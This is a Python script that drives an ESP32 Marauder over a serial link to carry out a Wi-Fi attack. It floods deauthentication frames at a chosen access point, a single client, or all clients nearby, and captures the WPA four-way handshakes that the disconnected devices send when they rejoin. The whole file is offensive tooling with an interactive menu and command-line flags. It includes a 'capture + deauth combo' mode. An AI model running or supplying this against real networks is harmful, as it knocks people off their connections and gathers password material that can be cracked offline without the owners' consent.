#!/usr/bin/env python3
"""
Direct ESP32 Marauder Handshake Capture
Captures handshakes directly via serial while deauth flooding
"""

import serial
import serial.tools.list_ports
import time
import re
import os
from datetime import datetime
import threading

class DirectHandshakeCapture:
    def __init__(self, port=None, baudrate=115200):
        self.port = port
        self.baudrate = baudrate
        self.ser = None
        self.running = False
        self.captured_handshakes = []
        self.handshake_patterns = [
            r"captured.*handshake",
            r"eapol.*frame",
            r"handshake.*complete",
            r"wpa.*handshake",
            r"4-way.*handshake"
        ]
        
    def find_marauder_port(self):
        """Find ESP32 Marauder serial port"""
        ports = serial.tools.list_ports.comports()
        
        for port in ports:
            print(f"Checking {port.device}: {port.description}")
            
            # Common Marauder identifiers
            if "CH340" in port.description or "CP2102" in port.description or "USB" in port.description:
                print(f"  ⭐ Possible Marauder found: {port.device}")
                
                # Try to connect and identify
                try:
                    test_ser = serial.Serial(port.device, 115200, timeout=2)
                    test_ser.write(b"\r\n")
                    time.sleep(0.5)
                    response = test_ser.read(1000).decode('utf-8', errors='ignore')
                    test_ser.close()
                    
                    if "marauder" in response.lower() or "esp32" in response.lower():
                        print(f"  ✅ Confirmed Marauder on {port.device}")
                        return port.device
                        
                except:
                    continue
        
        return None
    
    def connect(self):
        """Connect to ESP32 Marauder"""
        if not self.port:
            self.port = self.find_marauder_port()
            
        if not self.port:
            print("❌ No Marauder found!")
            return False
            
        try:
            self.ser = serial.Serial(self.port, self.baudrate, timeout=0.1)
            print(f"✅ Connected to {self.port}")
            
            # Clear buffer
            self.ser.flushInput()
            self.ser.flushOutput()
            
            # Send newline to wake up
            self.ser.write(b"\r\n")
            time.sleep(0.5)
            
            return True
            
        except Exception as e:
            print(f"❌ Connection error: {e}")
            return False
    
    def send_command(self, command):
        """Send command to ESP32"""
        if not self.ser:
            return None
            
        try:
            cmd = f"{command}\r\n".encode()
            self.ser.write(cmd)
            time.sleep(0.1)
            
            # Read response
            response = b""
            start_time = time.time()
            while time.time() - start_time < 2:  # 2 second timeout
                if self.ser.in_waiting:
                    response += self.ser.read(self.ser.in_waiting)
                else:
                    time.sleep(0.01)
                    
            return response.decode('utf-8', errors='ignore')
            
        except Exception as e:
            print(f"❌ Command error: {e}")
            return None
    
    def start_handshake_capture(self, channel=6, target_bssid=None, timeout=300):
        """Start handshake capture on ESP32"""
        print(f"🎯 Starting handshake capture on channel {channel}")
        
        # Set monitor mode
        self.send_command("set_mode monitor")
        time.sleep(1)
        
        # Set channel
        self.send_command(f"set_channel {channel}")
        time.sleep(1)
        
        # Start capture
        if target_bssid:
            cmd = f"start_capture -c {channel} -b {target_bssid} -t {timeout}"
        else:
            cmd = f"start_capture --all -t {timeout}"
            
        response = self.send_command(cmd)
        
        if response and "started" in response.lower():
            print("✅ Handshake capture started!")
            return True
        else:
            print(f"❌ Failed to start capture: {response[:200]}")
            return False
    
    def start_deauth_attack(self, target_bssid=None, client_mac=None, count=1000):
        """Start deauth attack"""
        print("💀 Starting deauth attack...")
        
        if target_bssid and client_mac:
            cmd = f"deauth -b {target_bssid} -c {client_mac} -n {count}"
        elif target_bssid:
            cmd = f"deauth -b {target_bssid} -n {count}"
        else:
            cmd = f"deauth_all -n {count}"
            
        response = self.send_command(cmd)
        
        if response and "started" in response.lower():
            print("✅ Deauth attack started!")
            return True
        else:
            print(f"❌ Failed to start deauth: {response[:200]}")
            return False
    
    def monitor_captures(self):
        """Monitor for captured handshakes"""
        print("👁️ Monitoring for handshakes...")
        print("Press Ctrl+C to stop")
        
        self.running = True
        last_check = time.time()
        
        try:
            while self.running:
                # Check for data
                if self.ser and self.ser.in_waiting:
                    data = self.ser.read(self.ser.in_waiting).decode('utf-8', errors='ignore')
                    
                    # Look for handshake indicators
                    for pattern in self.handshake_patterns:
                        matches = re.findall(pattern, data, re.IGNORECASE)
                        if matches:
                            timestamp = datetime.now().strftime("%H:%M:%S")
                            print(f"\n🎯 [{timestamp}] HANDSHAKE CAPTURED!")
                            print(f"   Match: {matches[0]}")
                            print(f"   Data: {data[:200]}...")
                            
                            # Store capture
                            self.captured_handshakes.append({
                                'timestamp': timestamp,
                                'match': matches[0],
                                'raw_data': data[:500]
                            })
                
                # Check for new files every 30 seconds
                if time.time() - last_check > 30:
                    last_check = time.time()
                    self.check_capture_files()
                    
                time.sleep(0.1)
                
        except KeyboardInterrupt:
            print("\n⏹️ Stopping monitor...")
            self.running = False
    
    def check_capture_files(self):
        """Check for captured handshake files"""
        print("📁 Checking for capture files...")
        
        response = self.send_command("ls /sd/captures/")
        
        if response:
            # Look for .pcap files
            pcap_files = re.findall(r'handshake.*\.pcap', response, re.IGNORECASE)
            
            if pcap_files:
                print(f"✅ Found {len(pcap_files)} capture file(s):")
                for file in pcap_files[:5]:  # Show first 5
                    print(f"   - {file}")
                    
                # Get file sizes
                for file in pcap_files[:3]:
                    size_response = self.send_command(f"stat /sd/captures/{file}")
                    if size_response:
                        size_match = re.search(r'Size:\s*(\d+)', size_response)
                        if size_match:
                            size_bytes = int(size_match.group(1))
                            print(f"     Size: {size_bytes:,} bytes")
            
            else:
                print("   No .pcap files found yet")
    
    def download_captures(self, output_dir="captures"):
        """Download captured handshake files"""
        if not os.path.exists(output_dir):
            os.makedirs(output_dir)
            
        # List files
        response = self.send_command("ls /sd/captures/")
        
        if not response:
            print("❌ Cannot list files")
            return
            
        pcap_files = re.findall(r'(handshake[^ \n]*\.pcap)', response)
        
        if not pcap_files:
            print("⚠️ No capture files found")
            return
            
        print(f"📥 Downloading {len(pcap_files)} file(s)...")
        
        downloaded = 0
        
        for filename in pcap_files:
            print(f"  Downloading {filename}...")
            
            # We can't easily download via serial without proper file transfer
            # This is a placeholder for actual implementation
            print(f"  ⚠️ Manual download needed:")
            print(f"    1. Use ESP32 web interface: http://192.168.4.1/files")
            print(f"    2. Or use serial terminal with file transfer")
            print(f"    3. File location: /sd/captures/{filename}")
            
            downloaded += 1
            
        print(f"\n✅ {downloaded} file(s) identified for download")
    
    def interactive_mode(self):
        """Interactive handshake capture mode"""
        print("\n" + "=" * 60)
        print("DIRECT ESP32 MARAUDER HANDSHAKE CAPTURE")
        print("=" * 60)
        
        # Find and connect
        if not self.connect():
            return
            
        print("\n🎯 Options:")
        print("1. Start handshake capture")
        print("2. Start deauth attack")
        print("3. Start both (capture + deauth)")
        print("4. Monitor captures")
        print("5. Check captured files")
        print("6. Download captures")
        print("7. Exit")
        
        while True:
            choice = input("\nSelect option (1-7): ").strip()
            
            if choice == "1":
                channel = input("Channel (default 6): ").strip()
                channel = int(channel) if channel else 6
                
                bssid = input("Target BSSID (blank for all): ").strip()
                bssid = bssid if bssid else None
                
                self.start_handshake_capture(channel=channel, target_bssid=bssid)
                
            elif choice == "2":
                bssid = input("Target BSSID (blank for broadcast): ").strip()
                bssid = bssid if bssid else None
                
                client = input("Client MAC (blank for all clients): ").strip()
                client = client if client else None
                
                self.start_deauth_attack(target_bssid=bssid, client_mac=client)
                
            elif choice == "3":
                print("🚀 Starting capture + deauth combo...")
                
                channel = input("Channel (default 6): ").strip()
                channel = int(channel) if channel else 6
                
                bssid = input("Target BSSID: ").strip()
                if not bssid:
                    print("❌ BSSID required for targeted attack")
                    continue
                    
                # Start capture
                self.start_handshake_capture(channel=channel, target_bssid=bssid)
                
                # Wait a moment
                time.sleep(2)
                
                # Start deauth
                self.start_deauth_attack(target_bssid=bssid)
                
                print("✅ Both capture and deauth started!")
                print("   Run option 4 to monitor captures")
                
            elif choice == "4":
                print("\n🎯 Starting monitor...")
                self.monitor_captures()
                
            elif choice == "5":
                self.check_capture_files()
                
            elif choice == "6":
                output_dir = input("Output directory (default 'captures'): ").strip()
                output_dir = output_dir if output_dir else "captures"
                self.download_captures(output_dir)
                
            elif choice == "7":
                print("👋 Exiting...")
                break
                
            else:
                print("❌ Invalid choice")

def main():
    import argparse
    
    parser = argparse.ArgumentParser(description='Direct ESP32 Marauder Handshake Capture')
    parser.add_argument('--port', help='Serial port (e.g., COM3)')
    parser.add_argument('--channel', type=int, default=6, help='WiFi channel')
    parser.add_argument('--bssid', help='Target BSSID')
    parser.add_argument('--deauth', action='store_true', help='Start deauth attack')
    parser.add_argument('--capture', action='store_true', help='Start handshake capture')
    parser.add_argument('--monitor', action='store_true', help='Monitor captures')
    parser.add_argument('--interactive', action='store_true', help='Interactive mode')
    
    args = parser.parse_args()
    
    capture = DirectHandshakeCapture(port=args.port)
    
    if args.interactive:
        capture.interactive_mode()
    else:
        if not capture.connect():
            return
            
        if args.capture:
            capture.start_handshake_capture(channel=args.channel, target_bssid=args.bssid)
            
        if args.deauth:
            capture.start_deauth_attack(target_bssid=args.bssid)
            
        if args.monitor:
            capture.monitor_captures()

if __name__ == "__main__":
    main()